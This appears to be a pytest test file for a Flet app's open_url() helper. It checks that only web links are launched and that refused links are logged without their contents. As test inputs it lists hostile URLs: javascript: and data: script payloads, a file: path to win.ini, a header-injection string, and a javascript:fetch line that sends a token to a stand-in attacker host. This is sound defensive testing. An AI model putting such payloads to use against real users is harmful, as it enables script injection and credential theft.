#!/usr/bin/env python3
"""
Authors: Ran# <ran.hash@proton.me>
Created: 2026/12/14 04:48:25.623467
Revised: 2026/12/16 01:27:35.878529

open_url() hands only web links (http, https, with a host) to the system
launcher. A link with any other scheme (file:, javascript:, an OS handler)
is refused with a line on screen and a warning that names the scheme, never
the whole URL. mailto: opens only where the caller asks for it (the app's
own contact addresses).
"""

import asyncio
import logging

import flet as ft
import pytest
from tests_support_social import fake_page, snackbar_texts, snackbars

from views.ui import open_url

REFUSED = "Something went wrong"


@pytest.fixture
def launched(monkeypatch) -> list[str]:
    """The URLs handed to the system launcher, in order."""
    urls: list[str] = []

    class _Launcher:
        async def launch_url(self, url: str) -> None:
            urls.append(url)

    monkeypatch.setattr("flet.UrlLauncher", _Launcher)
    return urls


def _page():
    page = fake_page(("/library",))
    page.run_task = lambda handler, *a, **k: asyncio.run(handler(*a, **k))
    return page


@pytest.mark.parametrize(
    "url",
    [
        "https://example.org/title/1",
        "http://example.org",
        "HTTPS://EXAMPLE.ORG/Case",
        "https://example.org:8443/a?b=c#d",
    ],
)
def test_web_links_are_opened(launched, url):
    page = _page()
    open_url(page, url)
    assert launched == [url]
    assert snackbars(page) == []


@pytest.mark.parametrize(
    "url",
    [
        "javascript:alert(1)",
        "JavaScript:alert(1)",
        "file:///C:/Windows/win.ini",
        "data:text/html,<script>x</script>",
        "ms-settings:privacy",
        "calc:",
        "https:///no-host",
        "http:",
        "",
        "example.org/no-scheme",
        "https://[broken",
        "https://example.org/\nLocation: evil",
        "https://exa\tmple.org",
        "https://example.org/a b",
    ],
)
def test_other_schemes_and_malformed_links_are_refused(launched, url):
    page = _page()
    open_url(page, url)
    assert launched == []
    assert snackbar_texts(page) == [REFUSED]
    assert snackbars(page)[0].bgcolor == ft.Colors.ERROR


def test_a_refused_link_logs_the_scheme_but_not_the_full_url(launched, caplog):
    leaky_link = "javascript:fetch('https://evil.example/?token=SECRET123')"
    with caplog.at_level(logging.WARNING):
        open_url(_page(), leaky_link)
    assert "javascript" in caplog.text
    assert "SECRET123" not in caplog.text
    assert "evil.example" not in caplog.text


def test_a_refused_link_without_a_scheme_logs_no_part_of_the_url(launched, caplog):
    with caplog.at_level(logging.WARNING):
        open_url(_page(), "secret-path-SECRET123")
    assert "SECRET123" not in caplog.text


def test_text_that_is_not_shaped_like_a_scheme_is_never_logged(launched, caplog):
    with caplog.at_level(logging.WARNING):
        open_url(_page(), "some words here: SECRET123")
    assert "SECRET123" not in caplog.text
    assert "some words" not in caplog.text


def test_mailto_is_refused_by_default(launched):
    page = _page()
    open_url(page, "mailto:someone@example.org")
    assert launched == []
    assert snackbar_texts(page) == [REFUSED]


def test_mailto_opens_when_the_caller_allows_it(launched):
    open_url(_page(), "mailto:someone@example.org?subject=Hi", allow_mailto=True)
    assert launched == ["mailto:someone@example.org?subject=Hi"]


def test_allow_mailto_does_not_open_other_schemes(launched):
    page = _page()
    open_url(page, "javascript:alert(1)", allow_mailto=True)
    assert launched == []
    assert snackbar_texts(page) == [REFUSED]
